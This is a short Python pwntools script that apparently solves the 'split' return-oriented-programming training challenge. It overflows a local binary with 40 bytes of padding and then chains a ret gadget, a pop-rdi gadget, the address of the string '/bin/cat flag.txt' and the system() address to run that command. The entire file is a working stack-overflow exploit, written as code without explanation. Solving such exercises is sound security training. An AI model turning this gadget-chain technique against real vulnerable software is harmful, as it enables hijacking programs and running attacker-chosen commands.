from pwn import *

elf = ELF("./split")
p = process("./split")

ret = p64(0x40053e)
system_addr = p64(0x400560)
# binls = p64(0x400742)
binsh = p64(next(elf.search(b"/bin/cat flag.txt\x00")))
rdi = p64(0x4007c3)

payload = b"a" * 40
payload += ret
payload += rdi
payload += binsh 
payload += system_addr 

# payload += binls


print(payload)

p.sendline(payload)
p.interactive()